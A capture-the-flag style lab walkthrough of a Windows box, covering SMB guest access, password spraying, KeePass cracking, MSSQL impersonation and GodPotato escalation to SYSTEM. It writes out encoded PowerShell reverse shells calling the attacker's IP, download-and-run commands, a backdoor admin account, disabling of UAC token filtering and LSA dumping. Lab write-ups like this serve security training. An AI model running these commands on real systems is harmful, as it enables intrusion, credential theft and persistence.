# Lab Report - New Hire


# Overview 
---
- **Difficulty**: Easy
- **Platform**: Windows
- **Link**: https://www.hacksmarter.org/courses/1b2c3202-4d4f-4d4d-98ec-f7dd9c873c52

## Resolution Summary 
---
Using Guest access to the HR SMB share, we retrieved a list of names as well as a default password for new accounts. Upon spraying the password to a generated list of usernames, we gained access as `tim.torner` to the IT share, which hosted a password-protected KDB file which we cracked open, allowing us to retrieve credentials for `fred.green` and gain a WinRM access on the target. Noticing a local MSSQL instance running, we exposed it using Ligolo-ng and authenticated to it. Finding out we could impersonate the `sa` user and executed OS commands, we gained a reverse shell as `sysadmin`, which had `SeImpersonatePrivilege` enabled. Finally, we used the `GodPotato` exploit to abuse `SeImpersonatePrivilege` and gained a SYSTEM reverse shell. 

# Walkthrough 
---
- First of all, we ran an Nmap scan in order to reveal available services. We noticed that SMB was running: 
```bash
sudo nmap 10.1.7.80 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Upon investigating the SMB server, we noticed that quest authentication was permitted, allowing us to list available shares. We discovered that we had `read` access to the `HR` share: 
```bash
nxc smb 10.1.7.80 -u 'guest' -p '' --shares
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- After accessing the HR share, we discovered several files, which we downloaded: 
```bash
smbclient //10.1.7.80/HR -U guest
get employees.eml
get New_Employees.pdf
exit
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- The `employees.eml` file was an email that allowed us to recover the default password for new employees: 
```bash
strings employees.eml
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- The `New_Employees.pdf` file was mentioning new hires within the company, allowing us to generate a list of plausible usernames:
```bash
/opt/UserEnum/username-anarchy/username-anarchy -i names.txt > possible_users.txt
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Using our list of usernames, we sprayed the default password we recovered earlier and discovered a two valid pairs of credentials: 
```bash
nxc smb 10.1.7.80 -u possible_users.txt -p 'MegaCorp2026!' --continue-on-success | grep -v "Guest"
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Using the credentials `tim.torner:MegaCorp2026!`, we gained read access to the IT share: 
```bash
nxc smb 10.1.7.80 -u tim.torner -p 'MegaCorp2026!' --shares
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- Upon accessing the IT share, we discovered a `Database.kdb` file, which we downloaded from the server:
```bash
smbclient //10.1.7.80/IT -U tim.torner
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- The database file was password-protected. Therefore, we extracted the hash and cracked it, allowing us to recover the cleartext password: 
```bash
keepass2john Database.kdb > kdb_hash.txt
john --wordlist=~/Downloads/rockyou.txt kdb_hash.txt
john  kdb_hash.txt --show
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- We accessed the database using KeepPassXC GUI for Linux. We had to:
	- Click `Import File`
	- Select `KeePass 1 Database`
	- Import the file, Input the password then click Continue.
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- We found a new set of credentials: 
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- We could find another valid pair of credentials, which would allow us to gain a shell access on the target:
```bash
nxc winrm 10.1.7.80 -u fred.green -p 7ERRI9Q0YEfvJYF
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Therefore, we obtained a WinRM session on the target as `fred.green`:
```bash
evil-winrm -i 10.1.7.80 -u fred.green -p '7ERRI9Q0YEfvJYF'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- When enumerated local services, we noticed that an MSSQL instance was available, but not accessible externally: 
```bash
netstat -ano | findstr TCP
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Knowing that, we aimed to expose the service in order to be able to access it from our attacking machine.
- First, we started the Ligolo proxy server and created an interface: 
```bash
sudo ./proxy -selfcert
interface_create --name ligolo
```
<p align="center">
  <img src="./assets/Screenshots/14-5.png" />
</p>


- Next, we started a python HTTP server to transfer the agent to the target: 
```bash
python3 -m http.server 445
```

- Afterwards, we downloaded the agent and started it on the victim host:
```bash
invoke-webrequest http://10.200.112.110:445/agent.exe -usebasicparsing -outfile C:\Users\fred.green\Desktop\agent.exe
C:\Users\fred.green\Desktop\agent.exe -connect 10.200.112.110:11601 -ignore-cert
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


- Next, we selected our agent's session, started the tunnel and added a route to expose local services: 
```bash
session
tunnel_start --tun ligolo
interface_add_route --name ligolo --route 240.0.0.1/32
```
<p align="center">
  <img src="./assets/Screenshots/16.png" />
</p>


- Following that, we logged into the MSSQL instance using our credentials `fred.green:7ERRI9Q0YEfvJYF`:
```bash
mssqlclient.py WIN-0MTGMLVOBBO/fred.green@240.0.0.1 -windows-auth
```
<p align="center">
  <img src="./assets/Screenshots/17.png" />
</p>


- We noticed that we could impersonate the `sa` user, which hold elevated privileges: 
```bash
enum_impersonate
```
<p align="center">
  <img src="./assets/Screenshots/18.png" />
</p>


- Therefore, we impersonated `sa`, enabled OS command execution and confirmed that we had `SeImpersonatePrivilege` enabled: 
```bash
exec_as_login sa
enable_xp_cmdshell
xp_cmdshell "whoami /priv"
```
<p align="center">
  <img src="./assets/Screenshots/19.png" />
</p>


- Knowing that, we transferred the `GodPotato` exploit to the target and confirmed that we had SYSTEM-level command execution: 
```bash
xp_cmdshell "powershell -c invoke-webrequest http://10.200.112.110:445/GodPotato-NET4.exe -usebasicparsing -outfile C:\Windows\Temp\GodPotato.exe"
xp_cmdshell "C:\Windows\Temp\GodPotato.exe -cmd ""whoami"""
```
<p align="center">
  <img src="./assets/Screenshots/20.png" />
</p>


- Having confirmed SYSTEM command execution, we executed a reverse shell to gain a stable shell session before running the exploit and gaining a SYSTEM shell:
- First, we set up a listener: 
```bash
penelope -p 80
```

```bash
EXEC xp_cmdshell 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADEAMgAuADEAMQAwACIALAA4ADAAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA';
```
<p align="center">
  <img src="./assets/Screenshots/21.png" />
</p>


- Having secured a more stable shell, we used it to run the GodPotato exploit and gain a SYSTEM shell: 
- First, we set up another listener: 
```bash
penelope -p 445
```

- Then we executed the exploit and gained a SYSTEM shell:
```powershell
C:\Windows\Temp\GodPotato.exe -cmd "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADEAMgAuADEAMQAwACIALAA0ADQANQApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA="
```
<p align="center">
  <img src="./assets/Screenshots/22.png" />
</p>


- From there, retrieving the `sysadmin` password can be done by dumping LSA using tools such as Mimikatz.

# Extra Mile 
---
- In this lab we tried at some point, using our SYSTEM command execution primitive with `GodPotato`, to create a new user and add him to the local administrators' group.
- This could be done with, which was what we used at first: 
```bash
C:\Windows\Temp\GodPotato.exe -cmd "net user hacker Password123 /add"
C:\Windows\Temp\GodPotato.exe -cmd "net localgroup administrators hacker /add"
```

- However, we could perform remote operations such as dumping LSA (silent failure): 
```bash
nxc smb 10.1.7.80 -u hacker -p 'P@ssword123' --lsa
```
<p align="center">
  <img src="./assets/Screenshots/side1.png" />
</p>


- The likely culprit here was Remote UAC / token filtering for local administrator accounts, which would provided us with a non-elevated token, preventing us from performing sensitive operations such as dumping LSA.
- It could be confirmed by inspecting the Remote UAC settings: 
```powershell
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

- For the default remote UAC behavior, we could expect either an empty output (our case) or the following one: 
```powershell
LocalAccountTokenFilterPolicy    REG_DWORD    0x0
```
<p align="center">
  <img src="./assets/Screenshots/side2.png" />
</p>


- Having a SYSTEM shell already, we could disabled the filtering: 
```powershell
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```
<p align="center">
  <img src="./assets/Screenshots/side3.png" />
</p>


- Finally, we were able to remotely dump LSA, as well as achieve persistence via our comprised `hacker` admin account: 
```bash
nxc smb 10.1.7.80 -u hacker -p 'P@ssword123' --lsa
```
<p align="center">
  <img src="./assets/Screenshots/side4.png" />
</p>


# Trophy 
---
**sysadmin password → `RRxcgEJSpZPnQAR90`**

# Lessons Learned
---
- When gaining an MSSQL session via `mssqlclient`, use the built-in commands for enumeration too instead of solely relying on SQL queries.

- Instead of using the GodPotato exploit directly within the MSSQL session, gain a stable shell on the target first, then run the exploit.

- If you can't perform elevated operations using an administrator account, the culprit might likely be the Remote UAC / token filtering for local administrator accounts. 
	- If we have sufficient privileges, it can be disabled with: 
```powershell
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```